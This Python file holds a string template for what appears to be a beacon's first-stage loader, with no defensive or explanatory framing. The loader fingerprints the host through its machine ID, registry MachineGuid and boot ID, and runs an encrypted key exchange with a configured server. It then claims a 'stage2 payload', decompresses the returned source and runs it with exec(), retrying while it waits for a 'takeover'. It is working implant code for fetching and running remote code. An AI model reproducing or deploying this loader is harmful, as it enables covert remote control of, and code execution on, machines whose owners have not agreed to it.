ONETIME_BOOTSTRAP_SOURCE = r'''
import base64
import hashlib
import json
import os
import random
import secrets
import socket
import ssl
import struct
import sys
import time
import urllib.request
import zlib

CONFIG = __ONETIME_CONFIG__
_prime = int(CONFIG["dh_prime"])
_private = secrets.randbelow(_prime - 3) + 2
_client_pub = str(pow(int(CONFIG.get("dh_generator", 2)), _private, _prime))
_shared = pow(int(CONFIG["dh_server_pub"]), _private, _prime)
_key = hashlib.sha256(
    str(_shared).encode("ascii") + b"onetime-kx-v1" + str(CONFIG["beacon_id"]).encode("utf-8")
).digest()

UDP_MAX_DATAGRAM = 1200
UDP_CHUNK_BYTES = 700

_ONBOARD_TRANSPORTS = {}


def _read_text_file(path):
    try:
        with open(path, "r", encoding="utf-8") as handle:
            return handle.read().strip()
    except Exception:
        return ""


def _detect_host_id():
    for path in ("/etc/machine-id", "/var/lib/dbus/machine-id"):
        value = _read_text_file(path)
        if value:
            return value
    if os.name == "nt":
        try:
            import winreg
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Cryptography") as key:
                value, _ = winreg.QueryValueEx(key, "MachineGuid")
                if value:
                    return str(value)
        except Exception:
            pass
    try:
        return socket.gethostname() or ""
    except Exception:
        return ""


def _detect_boot_id():
    value = _read_text_file("/proc/sys/kernel/random/boot_id")
    if value:
        return value
    if os.name == "nt":
        try:
            import ctypes
            ticks = int(ctypes.windll.kernel32.GetTickCount64())
            boot_epoch = int(round((time.time() - ticks / 1000.0) / 60.0))
            if boot_epoch > 0:
                return "win-" + str(boot_epoch)
        except Exception:
            pass
    return ""


_HOST_ID = _detect_host_id()
_BOOT_ID = _detect_boot_id()


def _transport_request(outer):
    protocol = str(CONFIG.get("protocol", "tcp")).lower()
    transport = _ONBOARD_TRANSPORTS.get(protocol)
    if not callable(transport):
        raise RuntimeError(f"onetime transport for protocol {protocol!r} is not injected")
    return transport(outer)


def _claim(waiter_id="", attempt=0):
    payload = {
        "sent_at": time.time(),
        "nonce": secrets.token_hex(16),
        "host_id": _HOST_ID,
        "boot_id": _BOOT_ID,
    }
    if waiter_id:
        payload["waiter_id"] = str(waiter_id)
        payload["attempt"] = int(attempt)
    raw = json.dumps(payload, ensure_ascii=False).encode("utf-8")
    sealed = seal(_key, raw, b"onetime-in")
    outer = {
        "kind": "onetime_claim",
        "payload_token": CONFIG["payload_token"],
        "beacon_id": CONFIG["beacon_id"],
        "client_pub": _client_pub,
        "data": base64.b64encode(sealed).decode("ascii"),
        "compact": True,
    }
    response = _transport_request(outer)
    if not isinstance(response, dict) or not response.get("data"):
        raise RuntimeError("empty claim response")
    raw_response = open_seal(_key, base64.b64decode(response["data"]), b"onetime-out")
    return json.loads(raw_response.decode("utf-8"))


def _response_source(response):
    if not isinstance(response, dict):
        return ""
    source = response.get("source", "") or ""
    packed = response.get("source_z", "") or ""
    if packed:
        source = zlib.decompress(base64.b64decode(packed)).decode("utf-8")
    return source


def _run_payload(source):
    try:
        _prefix = source.lstrip()[:40]
    except Exception:
        _prefix = ""
    _takeover = _prefix.startswith("_wait_for_takeover(")
    # Server-generated takeover chain snippets need the bootstrap globals; the
    # actual stage2 payload gets an isolated globals dict so the Python 2
    # compatibility prelude is applied exactly once instead of recursively
    # patching its own wrappers in the bootstrap namespace.
    if _takeover:
        scope = globals()
        scope["__file__"] = "<onetime-payload>"
    else:
        scope = {"__file__": "<onetime-payload>"}
    exec(compile(source, "<onetime-payload>", "exec"), scope, scope)


def _wait_for_takeover(waiter_id, retries, interval):
    total = max(1, int(retries))
    pause = max(0.0, float(interval))
    for attempt in range(1, total + 1):
        time.sleep(pause)
        try:
            response = _claim(waiter_id=waiter_id, attempt=attempt)
        except Exception:
            continue
        source = _response_source(response)
        if source:
            _run_payload(source)
            return
    raise SystemExit(0)


def main():
    try:
        response = _claim()
    except Exception as exc:
        print("one-time claim failed: " + str(exc), file=sys.stderr)
        raise SystemExit(1)
    source = _response_source(response)
    if not source:
        raise SystemExit(1)
    _run_payload(source)


# __ONBOARD_TRANSPORT_CODE__

main()
'''
